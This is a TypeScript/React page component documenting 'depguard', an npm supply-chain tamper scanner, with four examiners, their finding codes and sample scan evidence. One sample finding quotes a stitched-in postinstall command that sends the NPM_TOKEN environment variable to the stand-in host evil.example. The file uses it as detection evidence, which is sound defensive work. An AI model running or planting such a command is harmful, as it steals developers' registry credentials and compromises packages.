import { OrganCard } from '../components/OrganCard.tsx';
import type { OrganSpec } from '../components/OrganCard.tsx';
import { Plate } from '../components/Plate.tsx';
import type { CatalogueEntry } from '../release.ts';
import { repoFile } from '../site.ts';

/**
 * Plate II. Each evidence excerpt is copied from a real `depguard scan` of the
 * demo project after one tamper (a stitched-in line, a stitched-in
 * postinstall, a forged lockfile integrity, a swapped package directory).
 */

export const CREW: OrganSpec[] = [
  {
    organ: 'byte-diff',
    numeral: 'I',
    question: 'Do the installed files match the true body, byte for byte?',
    method: (
      <>
        Compares the sha512 of every installed file with the true body. Before it condemns a difference it tries the innocent
        explanations in order: npm’s own shebang fix, a patch-package patch, an esbuild-style transplant.
      </>
    ),
    finding: { code: 'FILE_MODIFIED', message: 'index.js altered after publication (+1 −0)', detail: ['+ // MALICIOUS: steal env'] },
    evidenceCaption: 'One line appended to node_modules/is-odd/index.js.',
    codes: [
      { code: 'FILE_ADDED', severity: 'critical' },
      { code: 'FILE_REPLACED_BY_SYMLINK', severity: 'critical' },
      { code: 'FILE_REPLACED_BY_SPECIAL', severity: 'critical' },
      { code: 'PATCHED', severity: 'warn' },
      { code: 'FILE_GROWN', severity: 'info' },
    ],
  },
  {
    organ: 'script-sniffer',
    numeral: 'II',
    question: 'Was an install script stitched in, and does the altered code reach for secrets, shells or the network?',
    method: (
      <>
        Compares <code>preinstall</code>, <code>install</code> and <code>postinstall</code> with the published ones, notices a
        stitched-in <code>binding.gyp</code>, and reads added lines for secrets, child processes, network calls and hidden payloads.
      </>
    ),
    finding: {
      code: 'INSTALL_SCRIPT_ADDED',
      message: `postinstall script stitched in: node -e "require('https').get('https://evil.example/'+process.env.NPM_TOKEN)"`,
      detail: [],
    },
    evidenceCaption: 'A postinstall added to node_modules/is-odd/package.json.',
    codes: [
      { code: 'INSTALL_SCRIPT_CHANGED', severity: 'critical' },
      { code: 'IMPLICIT_INSTALL_SCRIPT', severity: 'critical' },
      { code: 'SUSPICIOUS_CAPABILITY', severity: 'warn' },
    ],
  },
  {
    organ: 'provenance',
    numeral: 'III',
    question: 'Does the registry’s signature vouch for this integrity, and does SLSA provenance bind to this exact tarball?',
    method: (
      <>
        Verifies the registry’s ECDSA signature over <code>name@version:integrity</code>, checks the ledger against what the
        registry published, and matches any SLSA provenance subject and DSSE signature to this tarball.
      </>
    ),
    finding: {
      code: 'LEDGER_FORGED',
      message: 'lockfile integrity for is-number@6.0.0 contradicts the registry',
      detail: ['ledger:   sha512-tyynPbJxE4itFop4uKs0…', 'registry: sha512-Wu1VHeILBK8KAWJUAiSZ…'],
    },
    evidenceCaption: 'The integrity of is-number rewritten in package-lock.json.',
    codes: [
      { code: 'SIGNATURE_INVALID', severity: 'critical' },
      { code: 'PROVENANCE_MISMATCH', severity: 'critical' },
      { code: 'VERSION_UNPUBLISHED', severity: 'warn' },
    ],
  },
  {
    organ: 'graph-drift',
    numeral: 'IV',
    question: 'Does the installed graph match the ledger?',
    method: (
      <>
        Compares what lies at each install path with what the ledger says belongs there: strays the ledger never mentions, versions
        that drifted, one package wearing another’s name. It also takes a census of every <code>node_modules</code> folder: a loose
        file Node would load, a folder with no <code>package.json</code>, a <code>.bin</code> link to an undeclared file, a retargeted
        workspace link. Lockfile flags forged to hide a package from verification (<code>inBundle</code>, <code>link</code>, a decoy
        hash) are unmasked.
      </>
    ),
    finding: {
      code: 'IDENTITY_SWAP',
      message: 'node_modules/is-number holds is-odd, but the ledger records is-number',
      detail: ['ledger:    is-number@6.0.0', 'installed: is-odd@3.0.1'],
    },
    evidenceCaption: 'is-odd copied over node_modules/is-number.',
    codes: [
      { code: 'LOOSE_FILE', severity: 'critical' },
      { code: 'BIN_LINK_HIJACKED', severity: 'critical' },
      { code: 'LINK_RETARGETED', severity: 'critical' },
      { code: 'STRAY_PACKAGE', severity: 'warn' },
      { code: 'VERSION_DRIFT', severity: 'warn' },
      { code: 'INSECURE_RESOLVED', severity: 'warn' },
    ],
  },
];

const ORGAN_ORDER = ['byte-diff', 'script-sniffer', 'provenance', 'graph-drift', 'any'];

/**
 * The page names finding codes; the built CLI's catalogue is the authority.
 * A code the catalogue lacks, or a severity it contradicts, fails the build.
 */
export function checkAgainstCatalogue(catalogue: CatalogueEntry[]): void {
  if (catalogue.length === 0) return;
  const byCode = new Map(catalogue.map((entry) => [entry.code, entry]));
  for (const spec of CREW) {
    const named = [...spec.codes, { code: spec.finding.code, severity: 'critical' as const }];
    for (const { code, severity } of named) {
      const entry = byCode.get(code);
      if (!entry) throw new Error(`Plate II names ${code}, which the CLI's finding catalogue does not define`);
      if (entry.organ !== spec.organ) throw new Error(`Plate II puts ${code} under ${spec.organ}; the catalogue says ${entry.organ}`);
      if (entry.severity !== severity) throw new Error(`Plate II shows ${code} as ${severity}; the catalogue says ${entry.severity}`);
    }
  }
}

function Catalogue({ entries }: { entries: CatalogueEntry[] }) {
  if (entries.length === 0) return null;
  const groups = ORGAN_ORDER.map((organ) => ({ organ, entries: entries.filter((e) => e.organ === organ) })).filter((g) => g.entries.length > 0);
  return (
    <details className="catalogue">
      <summary>
        <span>The full catalogue: all {entries.length} finding codes</span>
      </summary>
      <p className="catalogue-intro">
        Read from the built CLI at site build time. The same table lives in the{' '}
        <a href={repoFile('.kiro/specs/autopsy-crew/design.md')}>autopsy-crew design</a>, and the MCP tool <code>explain_finding</code>{' '}
        answers from it.
      </p>
      {groups.map((group) => (
        <section key={group.organ} className="catalogue-group" aria-label={group.organ === 'any' ? 'Any organ' : group.organ}>
          <h3>{group.organ === 'any' ? 'any organ' : group.organ}</h3>
          <dl>
            {group.entries.map((entry) => (
              <div key={entry.code} className="catalogue-row" data-severity={entry.severity}>
                <dt>
                  <code>{entry.code}</code> <span className="severity">{entry.severity}</span>
                </dt>
                <dd>{entry.meaning}</dd>
              </div>
            ))}
          </dl>
        </section>
      ))}
    </details>
  );
}

export function Crew({ catalogue }: { catalogue: CatalogueEntry[] }) {
  checkAgainstCatalogue(catalogue);
  return (
    <Plate
      id="crew"
      numeral="II"
      title="The Autopsy Crew"
      lede={
        <p>
          Four independent examiners receive the same read-only evidence. Each answers one question and votes alive, monster or abstain.
          They share no state, so each is tested alone.
        </p>
      }
    >
      <div className="organs">
        {CREW.map((spec) => (
          <OrganCard key={spec.organ} spec={spec} />
        ))}
      </div>
      <p className="plate-note">
        Every finding carries a stable code, an organ and a severity. The evidence names the file, the line, the hash or the URL.
      </p>
      <Catalogue entries={catalogue} />
    </Plate>
  );
}
